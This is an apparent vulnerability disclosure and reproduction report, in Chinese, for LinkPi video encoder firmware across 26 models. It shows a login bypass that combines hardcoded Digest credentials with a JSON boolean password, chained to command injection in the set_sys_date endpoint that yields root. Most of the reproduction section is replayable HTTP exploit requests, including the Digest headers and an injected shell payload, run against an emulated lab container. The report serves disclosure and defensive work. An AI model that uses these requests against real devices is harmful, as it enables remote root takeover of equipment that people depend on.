# VULN-lph-login-typejuggling-auth-bypass —— LinkPi 20260930 多机型（26/28 机型 PASS，一 ID 一根因）：LPH 登录弱类型比较认证绕过（Digest 硬编码凭据 + `passwd=true` JSON 布尔绕过口令校验 → superadmin）

> **一 ID 一根因**：同一 ID 跨机型为同一根因，CVE 申请计一个 CVE，受影响机型在 affected 中逐机型列出。本文件是它的聚合文档。

- **受影响机型（26/28，均 PASS）**：c3531dv200, dec2, dp01, enc1, enc1pro, enc1v2, enc1v3, enc2, enc2v2_hi3531dv200, enc2v2_ss528, enc2v3, enc4_hi3531dv200, enc4_ss528, enc4s, enc4sp, enc5, enc5v2, enc8, enc9, encs1, encs1pro, encsh, encshv2, rec1, uvc2, vga1
- **代表机型**：`enc2v3`（SS528V100）——本目录 `poc/VULN-lph-login-typejuggling-auth-bypass.py`、`evidence/VULN-lph-login-typejuggling-auth-bypass.pcap` 取自该机型
- **证据**：`evidence/VULN-lph-login-typejuggling-auth-bypass.pcap`（120 帧，sha256 `7893d21b0ae945022f469a02525dceb16a3160c9377ff54aeb11cff0c8352916`，nonce `RV-07c4d55101f5010d645c9fac`）；`poc/VULN-lph-login-typejuggling-auth-bypass.py`
- **估计严重度**：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）
- **未列入机型（2/28）**：ahd01, mini（未取得 PASS 校验，不计入本 ID 的受影响机型声明）

## 受影响机型与逐机型证据（26/28）

| # | 机型 | 芯片 | 结论 | 校验时间 (UTC) | PCAP 帧数 | manifest 证据摘要 |
|---|---|---|---|---|---|---|
| 1 | c3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:34:03Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_c248c48e926f396b3667fb37_6483a023.txt -> 'LPHAUTH_RV_c248c48e926f396b3667fb37_6483a023 uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 2 | dec2 | SS626V100 | PASS | 2026-12-20T03:32:59Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_b9fac406a844e3d78fb8cecf_e3d1cd5a.txt -> 'LPHAUTH_RV_b9fac406a844e3d78fb8cecf_e3d1cd5a uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 3 | dp01 | SS524V100 | PASS | 2026-12-20T02:43:10Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_c70c4db64742ea73bae1f6a6_9c516670.txt -> 'LPHAUTH_RV_c70c4db64742ea73bae1f6a6_9c516670 uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 4 | enc1 | HI3520DV400 | PASS | 2026-12-19T17:15:55Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_63609a5990e5d94ad05fd8dc_8c66512a.txt -> 'LPHAUTH_RV_63609a5990e5d94ad05fd8dc_8c66512a uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 5 | enc1pro | SS928V100 | PASS | 2026-12-20T03:15:08Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_108d3f82d4eeca6f9d102795_6a515f9d.txt -> 'LPHAUTH_RV_108d3f82d4eeca6f9d102795_6a515f9d uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 6 | enc1v2 | HI3520DV400 | PASS | 2026-12-20T02:10:45Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_606013206e505916748f82b1_817e1cd9.txt -> 'LPHAUTH_RV_606013206e505916748f82b1_817e1cd9 uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 7 | enc1v3 | SS524V100 | PASS | 2026-12-20T01:24:11Z | 120 | Digest + passwd=true JSON bool logs in as superadmin (no password); System/set_sys_date exec -> uid=0(root); source 192.168.65.1 |
| 8 | enc2 | HI3531DV100 | PASS | 2026-12-20T02:07:50Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_eaa64e53be14c25390e627f1_f4c99417.txt -> 'LPHAUTH_RV_eaa64e53be14c25390e627f1_f4c99417 uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 9 | enc2v2_hi3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:11:44Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_f092e673f348eb7e79346b67_0751d28e.txt -> 'LPHAUTH_RV_f092e673f348eb7e79346b67_0751d28e uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 10 | enc2v2_ss528 | SS528V100 | PASS | 2026-12-20T02:56:46Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_1685391166e1c4dc062377f2_b0b7cce0.txt -> 'LPHAUTH_RV_1685391166e1c4dc062377f2_b0b7cce0 uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 11 | enc2v3 | SS528V100 | PASS | 2026-12-20T03:28:31Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_07c4d55101f5010d645c9fac_7e8294b9.txt -> 'LPHAUTH_RV_07c4d55101f5010d645c9fac_7e8294b9 uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 12 | enc4_hi3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:35:06Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_b553eb511b3e612b463ab18f_c7a29027.txt -> 'LPHAUTH_RV_b553eb511b3e612b463ab18f_c7a29027 uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 13 | enc4_ss528 | SS528V100 | PASS | 2026-12-20T02:51:09Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_91144480de6189b0b5453236_bf867df9.txt -> 'LPHAUTH_RV_91144480de6189b0b5453236_bf867df9 uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 14 | enc4s | SS524V100 | PASS | 2026-12-20T02:28:03Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_0b8b8ff14e7091ce48796358_97bad531.txt -> 'LPHAUTH_RV_0b8b8ff14e7091ce48796358_97bad531 uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 15 | enc4sp | SS528V100 | PASS | 2026-12-20T03:04:15Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_5ec2275eff993849a4319422_13fc86dc.txt -> 'LPHAUTH_RV_5ec2275eff993849a4319422_13fc86dc uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 16 | enc5 | HI3531DV100 | PASS | 2026-12-20T02:20:49Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_5d076f79d4f19eb61e242d62_c0439461.txt -> 'LPHAUTH_RV_5d076f79d4f19eb61e242d62_c0439461 uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 17 | enc5v2 | SS528V100 | PASS | 2026-12-20T04:00:52Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_9111825316dfeae6b8dca1b1_812a46fc.txt -> 'LPHAUTH_RV_9111825316dfeae6b8dca1b1_812a46fc uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 18 | enc8 | SS528V100 | PASS | 2026-12-20T02:55:36Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_4859424b556a926b7308c2c3_45f6fa52.txt -> 'LPHAUTH_RV_4859424b556a926b7308c2c3_45f6fa52 uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 19 | enc9 | HI3531DV100 | PASS | 2026-12-20T02:18:28Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_26fe8fe23f5af4be6f02de43_b943d79a.txt -> 'LPHAUTH_RV_26fe8fe23f5af4be6f02de43_b943d79a uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 20 | encs1 | SS524V100 | PASS | 2026-12-20T02:32:32Z | 120 | Digest + passwd=true JSON bool logs in as superadmin (no password); System/set_sys_date exec -> uid=0(root); source 192.168.65.1 |
| 21 | encs1pro | SS928V100 | PASS | 2026-12-20T03:21:55Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_8356586411374f526d32e3af_ccc93bc1.txt -> 'LPHAUTH_RV_8356586411374f526d32e3af_ccc93bc1 uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 22 | encsh | HI3521DV100 | PASS | 2026-12-20T02:03:48Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_f24ac7ccc43dafa3bfb4be8c_c070358a.txt -> 'LPHAUTH_RV_f24ac7ccc43dafa3bfb4be8c_c070358a uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 23 | encshv2 | SS524V100 | PASS | 2026-12-20T02:42:33Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_393867d11f1cc2d6c9be57e0_260a4960.txt -> 'LPHAUTH_RV_393867d11f1cc2d6c9be57e0_260a4960 uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 24 | rec1 | SS524V100 | PASS | 2026-12-20T02:44:29Z | 122 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_d38083ac60e92dc3343bca9e_26c31453.txt -> 'LPHAUTH_RV_d38083ac60e92dc3343bca9e_26c31453 uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 25 | uvc2 | SS524V100 | PASS | 2026-12-20T02:39:32Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_fa34007b95e79fda7982f13e_96debdad.txt -> 'LPHAUTH_RV_fa34007b95e79fda7982f13e_96debdad uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 26 | vga1 | SS524V100 | PASS | 2026-12-20T04:00:41Z | 120 | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n "data": {\n "enable": false,\n "server": "ntp1.aliyun.com",\n '; GET /config/LPHAUTH_RV_2d72b2819a0033e8d8710e78_e6e693c3.txt -> 'LPHAUTH_RV_2d72b2819a0033e8d8710e78_e6e693c3 uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |

> 逐机型的完整证据（pcap/poc/report/MANIFEST.json）保留在 28 个机型交付目录 `linkpi_<model>_20260930/`。

---

以下为代表机型 `enc2v3` 的完整复现报告（原文）：

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC2V3（SigmaStar SS528V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`）
- 组件：`/link/webflex/link/User/lph_login`（`Link\Api\User::lph_login`）、`/link/webflex/.htaccess`、`verify.php`
- 根因：
  - `lph_login()` 对请求 JSON 的 `passwd` 字段做弱类型比较（`==`/布尔上下文）而不是严格字符串比较：传 JSON 布尔 `true` 时与存储的 hash 比较为真，绕过口令。
  - Digest 认证凭据硬编码在 `verify.php`（`H-HASH`/`L-HASH`/`P-HASH`），任何客户端可用固定 Digest 头通过第一层。
- 触发：带 Digest 头 `POST /link/User/lph_login`，`user=superadmin`、`passwd=true`（JSON 布尔）→ 返回成功及 `Cookie`/`H-HASH`/`L-HASH`/`P-HASH`；用该会话访问 `System/get_ntpd` 200、`System/set_sys_date` 执行 `id` → root。
- 可观察现象（实测）：
  - 对照：无 Digest 头 → 401；Digest + 错误口令 → `用户名密码错误`；仅 Digest 调 `get_ntpd` → `请先登录`。
  - 触发：`passwd=true` 登录成功，返回会话；`/link/System/get_ntpd` 返回系统配置。
  - `System::set_sys_date` 注入 `id` 读回 `uid=0(root)`（证明认证绕过的后果）。
  - 容器内 `/proc/net/tcp` 显示非回环来源 192.168.65.1。
- 证据：`evidence/VULN-lph-login-typejuggling-auth-bypass.pcap`（120 帧，sha256 `7893d21b0ae945022f469a02525dceb16a3160c9377ff54aeb11cff0c8352916`）、`poc/VULN-lph-login-typejuggling-auth-bypass.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：无。默认 `/link/webflex/.htaccess` 为 LPH 认证模式 0（`verify=true&login=true`），Digest 校验与 `had_login()` 都启用。
- 不需要知道 admin/superadmin 口令；不需要会话；不依赖 `monitor.php` 的参数派发器缺陷（本条走完整带 gate 的 `/link/<Class>/<func>` 路由）。
- 以 superadmin 为目标（其默认哈希 `8136684ebace0b40094d37aecf66269f` 常见字典未命中）。
- 与已交付条目的关系：独立根因是认证逻辑本身；`System::set_sys_date` 的 exec 拼接在 `VULN-monitor-api-auth-bypass-rce` 已记为同一根因，本条只当作绕过后果证据。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc2v3-20260930.zip`（192,650,390 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc2v3-20260930.zip`；
  需经代理下载）
  - zip sha256：`7c27829c034662eba33ec65468fa1ba91c1a614a86ef9587eceed76ee4c83470`
  - 包内 `rootfs.ext4` 是 **Android sparse ext4 v1.0**（magic 0xed26ff3a，block=4096，total_blks=256000，
    4261 chunks，392,792,024 字节）sha256：`255d75174edeb9fa1063341b0b8dc28ee3fe019b2a235d88ae735ede8ad1162d`
  - 解包：`python3 tools/sparse_to_raw.py unz/rootfs.ext4 rootfs.raw`（raw 1000 MiB，sha256 `edb89e60a74eb09d039e2835994945c4068ad0ede730e794915a2a3db89dec83`）
    → `debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`）；包内另有 `kernel`、`u-boot.bin`、`record.ext4`、`update.bin` 等，
    未放进镜像。
  - 文件核对（对比同芯片 ENC2V2 SS528V100 20260930 的解包 rootfs）：全 rootfs 仅 13 个文件不同
    （`link/config/{fac,board.json,config.json,hardware.json,group.json,netManager.json}`、`link/config/default/`
    下对应 5 个、`link/script/developer/.git/{index,logs/HEAD}`；另有 enc2v2 残留 `.board.json.swp` 本机型没有）。
    `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。→ 既有 VULN 的 Web/脚本层根因原样存在。
- **镜像**：`linkpi-enc2v3:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样；**ARM aarch64**（glibc 2.29，`/lib/ld-linux-aarch64.so.1`）。
    宿主机同为 aarch64，但厂商静态二进制是自解包/自重定位启动，在 Apple-silicon 的 Docker VM CPU 上直接执行会
    SIGILL；因此厂商 php-fpm / nginx 都经 `qemu-aarch64-static`（7.2.22，Debian arm64 `qemu-user-static` 包）运行。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（PHP 8.0.28，php-fpm 以 root `-R` 运行）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（nginx **1.22.1** + nginx-http-flv-module **1.2.4**）。
  - `/usr/nginx/sbin/nginx` 是 lab wrapper（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.bin "$@"`），
    厂商原二进制未改保留为 `nginx.bin`（sha256 `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）。
    原因：php-fpm 在 qemu-user 下的 `exec()` 是宿主 execve，直接跑静态自解包 nginx 会 SIGILL，
    `relay.php root/setLphAuth` 的 `nginx -s reload` 必须经 wrapper 回到 qemu。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **本机型特征**（对比同芯片 ENC2V2 SS528V100 20260930）：
  1. 芯片 **SigmaStar SS528V100**，**ARM aarch64**（glibc 2.29）；
  2. `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致 → Web 层根因原样存在；
  3. **BusyBox v1.31.1**（2023-01-30 15:39:25 CST，md5 `3497401985270feb47a4fe20fe9d207b`）——
     `tar` 拒绝 symlink 成员；
  4. PHP 8.0.28 → `VULN-lph-login-typejuggling-auth-bypass` 仍可达；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610
     跳过 Monitor，`chip=SS528V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端。
     `VULN-jsonrpc-null-deref-dos` 按 ENC4S/ENC1 口径打 `/RPC6` Monitor（基线 `remote.getState`）实测 PASS；
  6. `/link/bin` 集合：Encoder、Logger、Monitor、NetManager、OLED、PortCtrl、PTZ、Scriptor、TFT、gdb、mqtt、rtc、sls、
     frpc、avahi-daemon、dbus-daemon、`onvif/`（`onvif_srvd`、`wsdd`）；
  7. `/etc/group`：`root::0:`，`audio:x:1001:root` → BusyBox `id` 输出
     `uid=0(root) gid=0(root) groups=0(root),1001(audio)`（gid 仍是 0，组名 root）；
  8. `service.json` 一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`ENC2V3`，model=`ENC2V3`，chip=`SS528V100`，`gpio.type`=sysfs、
     `gpio.mux`=`bspmm 0x010FF0048 0x1000`、`gpio.index`=`201`；`interfaceV` 为 HDMI-A / HDMI-B；
     `extraVo`=`HDMI2`、`eth1`=false、`remote`=true、`button`=false（ENC2V2 为 `extraVo`=VGA、`eth1`=true、`remote`=false）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc2v3_20260930 linkpi-enc2v3:20260930
PORT=$(docker port linkpi_enc2v3_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-lph-login-typejuggling-auth-bypass.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-lph-login-typejuggling-auth-bypass \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 18 | `POST /link/User/lph_login` | 401 |  |
| 32 | `POST /link/User/lph_login` | 200 |  |
| 46 | `POST /link/User/lph_login` | 200 |  |
| 60 | `POST /link/System/get_ntpd` | 200 |  |
| 74 | `POST /link/System/get_ntpd` | 200 |  |
| 88 | `POST /link/System/set_sys_date` | 200 |  |
| 101 | `GET /config/LPHAUTH_RV_07c4d55101f5010d645c9fac_7e8294b9.txt` | 200 | 96 |
| 113 | `GET /config/LPHAUTH_RV_07c4d55101f5010d645c9fac_7e8294b9_src.txt` | 200 | 3600 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-07c4d55101f5010d645c9fac
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=2a5de467cc86b4866eae12151092cc0c; path=/
Location: /login.php
```

### 第 2 步：对照：`POST /link/User/lph_login` 不带 Digest 头 → 401

```http
POST /link/User/lph_login HTTP/1.1
Accept-Encoding: identity
Content-Length: 72
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-07c4d55101f5010d645c9fac
Connection: close

{"username": "superadmin", "passwd": "008c5926ca861023c1d2a36653fd88e2"}
```

**关键响应**：

```http
HTTP/1.1 401 Unauthorized
Content-Type: application/json
Set-Cookie: PHPSESSID=2685f0387286dc0474e197635ae8e3f4; path=/

{
    "data": "",
    "status": "error",
    "msg": "认证失败"
}
```

### 第 3 步：对照：Digest（硬编码 `admin:admin`）+ 错误口令 → 200 `用户名密码错误`

```http
POST /link/User/lph_login HTTP/1.1
Accept-Encoding: identity
Content-Length: 54
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
Authorization: Digest username="admin", realm="lph_http", nonce="5f4e3d2c1b0a9988", uri="/link/User/lph_login", qop=auth, nc=00000001, cnonce="lpcnonce01", response="d16e142bbcdbb6c551f3232fa910ce5a"
X-Repro-Nonce: RV-07c4d55101f5010d645c9fac
Connection: close

{"username": "superadmin", "passwd": "wrong-7e8294b9"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=46b493d2635421cb9e8ada169650ef67; path=/

{
    "data": "",
    "status": "error",
    "msg": "用户名密码错误"
}
```

### 第 4 步：触发：Digest + `{"username":"superadmin","passwd":true}`（JSON 布尔）→ 200 返回会话（`L-HASH`/`P-HASH`/`H-HASH` + `PHPSESSID`）

```http
POST /link/User/lph_login HTTP/1.1
Accept-Encoding: identity
Content-Length: 42
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
Authorization: Digest username="admin", realm="lph_http", nonce="5f4e3d2c1b0a9988", uri="/link/User/lph_login", qop=auth, nc=00000001, cnonce="lpcnonce01", response="d16e142bbcdbb6c551f3232fa910ce5a"
X-Repro-Nonce: RV-07c4d55101f5010d645c9fac
Connection: close

{"username": "superadmin", "passwd": true}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=fe3e8b98bf5f2f6c2c598686b4b45d58; path=/

{
    "data": {
        "L-HASH": "ba5ee2e4f01c480a04d40964e6174469f8168158",
        "P-HASH": "32d7cbe934e589192ebfef483d700a8185c606e9",
        "H-HASH": "84a431da7b95d2531967bc4b6a53eabf38a659d8",
        "Cookie": "PHPSESSID=fe3e8b98bf5f2f6c2c598686b4b45d58"
    },
    "status": "success",
    "msg": "登录成功"
}
```

### 第 5 步：对照：仅 Digest 调 `/link/System/get_ntpd` → 200 `请先登录`（普通路由要求 API 会话）

```http
POST /link/System/get_ntpd HTTP/1.1
Accept-Encoding: identity
Content-Length: 2
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
Authorization: Digest username="admin", realm="lph_http", nonce="5f4e3d2c1b0a9988", uri="/link/System/get_ntpd", qop=auth, nc=00000001, cnonce="lpcnonce01", response="734d8e6f9b4dfb53ed90b3a555004a4f"
X-Repro-Nonce: RV-07c4d55101f5010d645c9fac
Connection: close

{}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=edbc5fb081c7609c3bd126d9b63605d7; path=/

{
    "data": "",
    "status": "error",
    "msg": "请先登录"
}
```

### 第 6 步：利用：带伪造会话头调 `POST /link/System/set_sys_date` → 200 `success`（`sysDate` 注入 `; id >> …`）

```http
POST /link/System/set_sys_date HTTP/1.1
Accept-Encoding: identity
Content-Length: 312
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
Cookie: PHPSESSID=fe3e8b98bf5f2f6c2c598686b4b45d58
L-Hash: ba5ee2e4f01c480a04d40964e6174469f8168158
P-Hash: 32d7cbe934e589192ebfef483d700a8185c606e9
H-Hash: 84a431da7b95d2531967bc4b6a53eabf38a659d8
Authorization: Digest username="admin", realm="lph_http", nonce="5f4e3d2c1b0a9988", uri="/link/System/set_sys_date", qop=auth, nc=00000001, cnonce="lpcnonce01", response="f605942c2ad12426ec430e7cdd0c2ab6"
X-Repro-Nonce: RV-07c4d55101f5010d645c9fac
Connection: close

{"sysDate": "2026/01/01/00:00:00; echo LPHAUTH_RV_07c4d55101f5010d645c9fac_7e8294b9 > /link/config/LPHAUTH_RV_07c4d55101f5010d645c9fac_7e8294b9.txt; id >> /link/config/LPHAUTH_RV_07c4d55101f5010d645c9fac_7e8294b9.txt; cat /proc/net/tcp > /link/config/LPHAUTH_RV_07c4d55101f5010d645c9fac_7e8294b9_src.txt; #/5/6"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "data": "",
    "status": "success",
    "msg": "执行完成"
}
```

### 第 7 步：读回：`GET /config/LPHAUTH_<nonce>_<rand>.txt` → `uid=0(root)`

```http
GET /config/LPHAUTH_RV_07c4d55101f5010d645c9fac_7e8294b9.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-07c4d55101f5010d645c9fac
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

LPHAUTH_RV_07c4d55101f5010d645c9fac_7e8294b9
uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 8 步：来源：`GET /config/LPHAUTH_<nonce>_<rand>_src.txt`

```http
GET /config/LPHAUTH_RV_07c4d55101f5010d645c9fac_7e8294b9_src.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-07c4d55101f5010d645c9fac
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
